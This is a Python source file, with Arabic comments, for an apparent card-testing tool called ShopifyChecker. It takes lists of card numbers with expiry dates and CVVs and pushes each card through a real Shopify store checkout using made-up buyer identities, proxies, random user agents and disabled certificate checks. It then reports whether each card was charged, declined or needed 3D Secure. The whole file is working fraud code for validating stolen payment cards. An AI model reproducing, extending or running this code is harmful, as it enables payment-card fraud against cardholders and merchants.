"""engine.py — واجهة متوافقة مع main.py حول ShopifyAuto الأصلي.
- parse_card: يقبل كل التنسيقات ويُرجع tuple (num, mm, yy, cvv)
- mask, CREDIT: للعرض
- ShopifyChecker: واجهة async check تُرجع dict موحد
"""
import asyncio
import json
import random
import re
import sys
import time
from urllib.parse import urlparse

import httpx
from fake_useragent import UserAgent

try:
    sys.stdout.reconfigure(encoding="utf-8")
except AttributeError:
    pass


CREDIT = "Eng Obeida Hamdan © 2024"


# ─────────────────────────── مساعدات ───────────────────────────
def mask(card: str) -> str:
    """4242424242424242 → 4242****4242"""
    s = re.sub(r"\D", "", str(card or ""))
    if len(s) < 8:
        return s or "-"
    return f"{s[:4]}****{s[-4:]}"


# أنماط البطاقات (لاكتشاف النوع — لا يؤثر على parse_card)
CARD_PATTERNS = {
    "visa":       (r"^4", 13, 19),
    "mastercard": (r"^(5[1-5]|2[2-7])", 16, 16),
    "amex":       (r"^3[47]", 15, 15),
    "discover":   (r"^6(?:011|5)", 16, 19),
    "jcb":        (r"^35", 16, 19),
    "diners":     (r"^3(?:0[0-5]|[68])", 14, 16),
    "maestro":    (r"^(50|5[6-9]|6[0-9])", 12, 19),
    "unionpay":   (r"^62", 16, 19),
}


def detect_brand(num: str) -> str:
    for brand, (pattern, _, _) in CARD_PATTERNS.items():
        if re.match(pattern, num):
            return brand
    return "unknown"


def luhn_check(num: str) -> bool:
    digits = [int(d) for d in num]
    odd = digits[-1::-2]
    even = digits[-2::-2]
    total = sum(odd) + sum(sum(divmod(d * 2, 10)) for d in even)
    return total % 10 == 0


def parse_card(raw):
    """يقبل جميع التنسيقات ويرجع tuple (num, mm, yy, cvv) أو None.

    صيغ مدعومة:
      5143773204700362|04|2030|340
      5143773204700909|01|30|480
      5143773204700362 04 2030 340
      5143773204700362,04,30,480
      5143773204700362/04/2030/340
      5143773204700362:04:30:340
      5143 7732 0470 0362|04|30|340   (مسافات داخل الرقم)
      5143773204700362|4|2030|340     (شهر رقم واحد → 04)
    """
    if not raw:
        return None
    s = str(raw).strip()
    if not s or s.startswith("#"):
        return None

    # توحيد كل الفواصل إلى |
    s = re.sub(r"[\s,;:/|\\\-]+", "|", s)
    parts = [p.strip() for p in s.split("|") if p.strip()]
    if len(parts) < 4:
        return None

    num, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]

    # الرقم
    num = re.sub(r"\D", "", num)
    if not num.isdigit() or not 13 <= len(num) <= 19:
        return None

    # الشهر
    if not mm.isdigit():
        return None
    m = int(mm)
    if not 1 <= m <= 12:
        return None
    mm = f"{m:02d}"

    # السنة
    if not yy.isdigit():
        return None
    if len(yy) == 4:
        yy = yy[2:]
    elif len(yy) == 1:
        yy = "0" + yy
    elif len(yy) != 2:
        return None

    # CVV
    cvv = re.sub(r"\D", "", cvv)
    if len(cvv) not in (3, 4):
        return None

    return (num, mm, yy, cvv)


def find_between(s, start, end):
    try:
        if start in s and end in s:
            return (s.split(start))[1].split(end)[0]
        return ""
    except Exception:
        return ""


# ─────────────────────────── ShopifyAuto الأصلي ───────────────────────────
class ShopifyAuto:
    def __init__(self):
        self.user_agent = UserAgent().random
        self.last_price = None

    async def get_random_info(self):
        us_addresses = [
            {"add1": "123 Main St", "city": "Portland", "state": "Maine",
             "state_short": "ME", "zip": "04101"},
            {"add1": "456 Oak Ave", "city": "Portland", "state": "Maine",
             "state_short": "ME", "zip": "04102"},
            {"add1": "789 Pine Rd", "city": "Portland", "state": "Maine",
             "state_short": "ME", "zip": "04103"},
            {"add1": "321 Elm St", "city": "Bangor", "state": "Maine",
             "state_short": "ME", "zip": "04401"},
            {"add1": "654 Maple Dr", "city": "Lewiston", "state": "Maine",
             "state_short": "ME", "zip": "04240"},
        ]
        address = random.choice(us_addresses)
        first_name = random.choice(["John", "Emily", "Alex", "Sarah", "Michael",
                                    "Jessica", "David", "Lisa"])
        last_name = random.choice(["Smith", "Johnson", "Williams", "Brown",
                                   "Garcia", "Miller", "Davis"])
        email = f"{first_name.lower()}.{last_name.lower()}{random.randint(1, 999)}@gmail.com"
        valid_phones = ["2025550199", "3105551234", "4155559876", "6175550123",
                        "9718081573", "2125559999", "7735551212", "4085556789"]
        phone = random.choice(valid_phones)
        return {
            "fname": first_name, "lname": last_name, "email": email,
            "phone": phone, "add1": address["add1"], "city": address["city"],
            "state": address["state"], "state_short": address["state_short"],
            "zip": address["zip"],
        }


# ─────────────────────────── الواجهة الموحدة ───────────────────────────
class ShopifyChecker:
    """واجهة موحدة تُرجع dict: {status, card, message, price, order, elapsed, proxy}."""

    async def check(self, site, cc, mm, yy, cvv, mode="charge", proxy=None, log=None):
        t0 = time.time()
        card_str = f"{cc}|{mm}|{yy}|{cvv}"

        def _log(msg):
            if log:
                try:
                    log(msg)
                except Exception:
                    pass

        result = {
            "status": "ERROR",
            "card": mask(cc),
            "message": "",
            "price": None,
            "order": None,
            "elapsed": 0,
            "proxy": proxy or "-",
            "site": site,
        }

        try:
            shop = ShopifyAuto()

            client_kwargs = dict(
                follow_redirects=True,
                timeout=30.0,
                verify=False,
                headers={"user-agent": shop.user_agent},
            )
            if proxy:
                client_kwargs["proxy"] = proxy

            async with httpx.AsyncClient(**client_kwargs) as session:
                site_url = site.rstrip("/")
                if not site_url.startswith("http"):
                    site_url = "https://" + site_url

                product_header = {
                    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "accept-language": "en-US,en;q=0.6",
                    "user-agent": shop.user_agent,
                }

                # ─── 1) جلب المنتج ───
                try:
                    pr = await session.get(f"{site_url}/products.json",
                                           headers=product_header)
                    products_data = pr.json()
                    product = products_data["products"][0]
                    variant_id = product["variants"][0]["id"]
                    product_handle = product["handle"]
                    price = product["variants"][0]["price"]
                    result["price"] = f"${price}"
                    _log(f"product: {product['title']} · {price}")
                except Exception as e:
                    result["message"] = f"فشل جلب المنتج: {type(e).__name__}"
                    result["elapsed"] = int(time.time() - t0)
                    return result

                # ─── 2) زيارة صفحة المنتج ───
                try:
                    await session.get(f"{site_url}/products/{product_handle}",
                                      headers=product_header)
                    await session.get(f"{site_url}/cart.js", headers=product_header)
                except Exception as e:
                    _log(f"product page: {e}")

                # ─── 3) إضافة للسلة ───
                add_data = {"id": str(variant_id), "quantity": "1",
                            "form_type": "product"}
                try:
                    r = await session.post(f"{site_url}/cart/add.js",
                                           headers=product_header, data=add_data)
                    if r.status_code != 200:
                        result["message"] = f"فشل الإضافة للسلة: HTTP {r.status_code}"
                        result["elapsed"] = int(time.time() - t0)
                        return result
                except Exception as e:
                    result["message"] = f"فشل الإضافة للسلة: {type(e).__name__}"
                    result["elapsed"] = int(time.time() - t0)
                    return result

                # ─── 4) token + checkout ───
                try:
                    cart_response = await session.get(f"{site_url}/cart.js",
                                                      headers=product_header)
                    cart_data = cart_response.json()
                    token = cart_data["token"]
                except Exception as e:
                    result["message"] = f"فشل جلب token السلة: {type(e).__name__}"
                    result["elapsed"] = int(time.time() - t0)
                    return result

                checkout_headers = {
                    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "content-type": "application/x-www-form-urlencoded",
                    "origin": site_url,
                    "referer": f"{site_url}/cart",
                    "upgrade-insecure-requests": "1",
                    "user-agent": product_header["user-agent"],
                }

                try:
                    await session.get(f"{site_url}/checkout", headers=checkout_headers)
                    checkout_response = await session.post(
                        f"{site_url}/cart", headers=checkout_headers,
                        data={"checkout": "", "updates[]": "1"})
                    response_text = checkout_response.text
                except Exception as e:
                    result["message"] = f"فشل checkout: {type(e).__name__}"
                    result["elapsed"] = int(time.time() - t0)
                    return result

                # ─── 5) استخراج tokens ───
                st_match = re.search(
                    r'name="serialized-sessionToken"\s+content="&quot;([^"]+)&quot;"',
                    response_text)
                session_token = st_match.group(1) if st_match else None
                queue_token = find_between(response_text, "queueToken&quot;:&quot;", "&quot;")
                stable_id = find_between(response_text, "stableId&quot;:&quot;", "&quot;")
                payment_id = find_between(response_text,
                                          "paymentMethodIdentifier&quot;:&quot;", "&quot;")

                if not session_token or not queue_token or not stable_id:
                    result["message"] = "لم يتم استخراج tokens من checkout"
                    result["elapsed"] = int(time.time() - t0)
                    return result

                # ─── 6) إنشاء جلسة الدفع ───
                info = await shop.get_random_info()
                fname, lname = info["fname"], info["lname"]
                email, phone = info["email"], info["phone"]
                add1, city = info["add1"], info["city"]
                state_short, zip_code = info["state_short"], str(info["zip"])

                endpoints = [
                    "https://deposit.us.shopifycs.com/sessions",
                    "https://checkout.pci.shopifyinc.com/sessions",
                    "https://checkout.shopifycs.com/sessions",
                ]
                sessionid = None
                for ep in endpoints:
                    try:
                        sh = {
                            "accept": "application/json",
                            "content-type": "application/json",
                            "origin": "https://checkout.shopifycs.com",
                            "referer": "https://checkout.shopifycs.com/",
                            "user-agent": shop.user_agent,
                        }
                        payload = {
                            "credit_card": {
                                "number": cc,
                                "month": mm,
                                "year": yy,
                                "verification_value": cvv,
                                "name": f"{fname} {lname}",
                            },
                            "payment_session_scope": urlparse(site_url).netloc,
                        }
                        sr = await session.post(ep, headers=sh, json=payload)
                        if sr.status_code == 200 and "id" in sr.json():
                            sessionid = sr.json()["id"]
                            break
                    except Exception:
                        continue

                if not sessionid:
                    result["message"] = "فشل إنشاء جلسة الدفع"
                    result["elapsed"] = int(time.time() - t0)
                    return result

                # ─── 7) GraphQL submit ───
                graphql_url = f"{site_url}/checkouts/unstable/graphql"
                graphql_headers = {
                    "accept": "application/json",
                    "content-type": "application/json",
                    "origin": site_url,
                    "referer": f"{site_url}/",
                    "user-agent": shop.user_agent,
                    "x-checkout-one-session-token": session_token,
                    "x-checkout-web-deploy-stage": "production",
                    "x-checkout-web-server-handling": "fast",
                    "x-checkout-web-source-id": token,
                }
                random_page_id = (
                    f"{random.randint(10000000, 99999999):08x}-"
                    f"{random.randint(1000, 9999):04X}-"
                    f"{random.randint(1000, 9999):04X}-"
                    f"{random.randint(1000, 9999):04X}-"
                    f"{random.randint(100000000000, 999999999999):012X}"
                )

                graphql_payload = self._build_graphql_payload(
                    session_token, queue_token, stable_id, payment_id,
                    add1, city, state_short, zip_code, fname, lname, phone, email,
                    variant_id, token, random_page_id, site_url, sessionid)

                receipt_id = None
                for attempt in range(2):
                    try:
                        gr = await session.post(graphql_url, headers=graphql_headers,
                                                json=graphql_payload)
                        if gr.status_code != 200:
                            if attempt == 0:
                                await asyncio.sleep(2)
                                continue
                            result["message"] = f"GraphQL HTTP {gr.status_code}"
                            result["elapsed"] = int(time.time() - t0)
                            return result

                        data = gr.json()
                        completion = data.get("data", {}).get("submitForCompletion", {})

                        if completion.get("receipt"):
                            receipt_id = completion["receipt"].get("id")

                        if completion.get("errors"):
                            codes = [e.get("code") for e in completion["errors"] if "code" in e]
                            soft = {"TAX_NEW_TAX_MUST_BE_ACCEPTED", "WAITING_PENDING_TERMS"}
                            non_soft = [c for c in codes if c not in soft]
                            if non_soft:
                                result["status"] = self._map_error(non_soft)
                                result["message"] = ", ".join(non_soft)
                                result["elapsed"] = int(time.time() - t0)
                                return result
                            if attempt == 0 and all(c in soft for c in codes):
                                await asyncio.sleep(2)
                                continue

                        if completion.get("reason"):
                            result["status"] = "DECLINED"
                            result["message"] = completion["reason"]
                            result["elapsed"] = int(time.time() - t0)
                            return result

                        if receipt_id:
                            break
                    except Exception as e:
                        if attempt == 0:
                            await asyncio.sleep(2)
                            continue
                        result["message"] = f"GraphQL: {type(e).__name__}"
                        result["elapsed"] = int(time.time() - t0)
                        return result

                if not receipt_id:
                    result["message"] = "لم يتم استلام receipt"
                    result["elapsed"] = int(time.time() - t0)
                    return result

                # ─── 8) Polling ───
                poll_payload = self._build_poll_payload(receipt_id, session_token)
                for _ in range(10):
                    await asyncio.sleep(3)
                    try:
                        pr = await session.post(graphql_url, headers=graphql_headers,
                                                json=poll_payload)
                        if pr.status_code != 200:
                            continue
                        receipt = pr.json().get("data", {}).get("receipt", {})
                        typename = receipt.get("__typename", "")

                        if typename == "ProcessedReceipt" or "orderIdentity" in receipt:
                            result["status"] = "CHARGED"
                            result["order"] = (receipt.get("orderIdentity") or {}).get("id", "N/A")
                            result["message"] = "Payment Successful"
                            result["elapsed"] = int(time.time() - t0)
                            return result

                        if typename == "ActionRequiredReceipt":
                            result["status"] = "3DS"
                            result["message"] = "3D Secure required"
                            result["elapsed"] = int(time.time() - t0)
                            return result

                        if typename == "FailedReceipt":
                            err = (receipt.get("processingError") or {}).get(
                                "code", "DECLINED")
                            result["status"] = "DECLINED"
                            result["message"] = err
                            result["elapsed"] = int(time.time() - t0)
                            return result
                    except Exception:
                        continue

                result["status"] = "UNKNOWN"
                result["message"] = "انتهت المحاولات دون نتيجة"
                result["elapsed"] = int(time.time() - t0)
                return result

        except httpx.TimeoutException:
            result["message"] = "مهلة"
        except httpx.ConnectError:
            result["message"] = "فشل الاتصال"
        except httpx.ProxyError:
            result["message"] = "خطأ بروكسي"
        except Exception as e:
            result["message"] = f"{type(e).__name__}: {str(e)[:80]}"

        result["elapsed"] = int(time.time() - t0)
        return result

    def _map_error(self, codes):
        codes = [c.upper() for c in codes]
        for c in codes:
            if "DECLIN" in c or "INSUFFICIENT" in c or "CARD" in c:
                return "DECLINED"
            if "3DS" in c or "AUTHENTICATION" in c:
                return "3DS"
        return "ERROR"

    def _build_graphql_payload(self, session_token, queue_token, stable_id,
                               payment_id, add1, city, state_short, zip_code,
                               fname, lname, phone, email, variant_id, token,
                               random_page_id, site_url, sessionid):
        address = {
            "streetAddress": {
                "address1": add1, "address2": "", "city": city,
                "countryCode": "US", "postalCode": zip_code, "company": "",
                "firstName": fname, "lastName": lname,
                "zoneCode": state_short, "phone": phone,
            }
        }
        return {
            "query": "mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,$metafields:[MetafieldInput!],$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,$analytics:AnalyticsInput){submitForCompletion(input:$input attemptToken:$attemptToken metafields:$metafields postPurchaseInquiryResult:$postPurchaseInquiryResult analytics:$analytics){...on SubmitSuccess{receipt{...ReceiptDetails __typename}__typename}...on SubmitAlreadyAccepted{receipt{...ReceiptDetails __typename}__typename}...on SubmitFailed{reason __typename}...on SubmitRejected{errors{...on NegotiationError{code localizedMessage __typename}__typename}__typename}...on Throttled{pollAfter pollUrl queueToken __typename}...on CheckpointDenied{redirectUrl __typename}...on SubmittedForCompletion{receipt{...ReceiptDetails __typename}__typename}__typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token __typename}...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id __typename}...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated __typename}__typename}__typename}__typename}",
            "variables": {
                "input": {
                    "checkpointData": None,
                    "sessionInput": {"sessionToken": session_token},
                    "queueToken": queue_token,
                    "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                    "delivery": {
                        "deliveryLines": [{
                            "selectedDeliveryStrategy": {
                                "deliveryStrategyMatchingConditions": {
                                    "estimatedTimeInTransit": {"any": True},
                                    "shipments": {"any": True},
                                },
                                "options": {},
                            },
                            "targetMerchandiseLines": {"lines": [{"stableId": stable_id}]},
                            "destination": address,
                            "deliveryMethodTypes": ["SHIPPING"],
                            "expectedTotalPrice": {"any": True},
                            "destinationChanged": True,
                        }],
                        "noDeliveryRequired": [],
                        "useProgressiveRates": False,
                        "prefetchShippingRatesStrategy": None,
                    },
                    "merchandise": {
                        "merchandiseLines": [{
                            "stableId": stable_id,
                            "merchandise": {
                                "productVariantReference": {
                                    "id": f"gid://shopify/ProductVariantMerchandise/{variant_id}",
                                    "variantId": f"gid://shopify/ProductVariant/{variant_id}",
                                    "properties": [],
                                    "sellingPlanId": None,
                                    "sellingPlanDigest": None,
                                },
                            },
                            "quantity": {"items": {"value": 1}},
                            "expectedTotalPrice": {"any": True},
                            "lineComponentsSource": None,
                            "lineComponents": [],
                        }],
                    },
                    "payment": {
                        "totalAmount": {"any": True},
                        "paymentLines": [{
                            "paymentMethod": {
                                "directPaymentMethod": {
                                    "paymentMethodIdentifier": payment_id,
                                    "sessionId": sessionid,
                                    "billingAddress": address,
                                    "cardSource": None,
                                },
                            },
                            "amount": {"any": True},
                            "dueAt": None,
                        }],
                        "billingAddress": address,
                    },
                    "buyerIdentity": {
                        "buyerIdentity": {
                            "presentmentCurrency": "USD",
                            "countryCode": "US",
                        },
                        "contactInfoV2": {
                            "emailOrSms": {"value": email, "emailOrSmsChanged": False},
                        },
                        "marketingConsent": [{"email": {"value": email}}],
                        "shopPayOptInPhone": {"countryCode": "US"},
                    },
                    "tip": {"tipLines": []},
                    "taxes": {
                        "proposedAllocations": None,
                        "proposedTotalAmount": {"value": {"amount": "0", "currencyCode": "USD"}},
                        "proposedTotalIncludedAmount": None,
                        "proposedMixedStateTotalAmount": None,
                        "proposedExemptions": [],
                    },
                    "note": {"message": None, "customAttributes": []},
                    "localizationExtension": {"fields": []},
                    "nonNegotiableTerms": None,
                    "scriptFingerprint": {
                        "signature": None, "signatureUuid": None,
                        "lineItemScriptChanges": [], "paymentScriptChanges": [],
                        "shippingScriptChanges": [],
                    },
                    "optionalDuties": {"buyerRefusesDuties": False},
                },
                "attemptToken": f"{token}-{random.random()}",
                "metafields": [],
                "analytics": {
                    "requestUrl": f"{site_url}/checkouts/cn/{token}",
                    "pageId": random_page_id,
                },
            },
            "operationName": "SubmitForCompletion",
        }

    def _build_poll_payload(self, receipt_id, session_token):
        return {
            "query": "query PollForReceipt($receiptId:ID!,$sessionToken:String!){receipt(receiptId:$receiptId,sessionInput:{sessionToken:$sessionToken}){...ReceiptDetails __typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token redirectUrl orderIdentity{buyerIdentifier id __typename}__typename}...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}__typename}__typename}...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated hasOffsitePaymentMethod __typename}__typename}__typename}__typename}",
            "variables": {"receiptId": receipt_id, "sessionToken": session_token},
            "operationName": "PollForReceipt",
        }
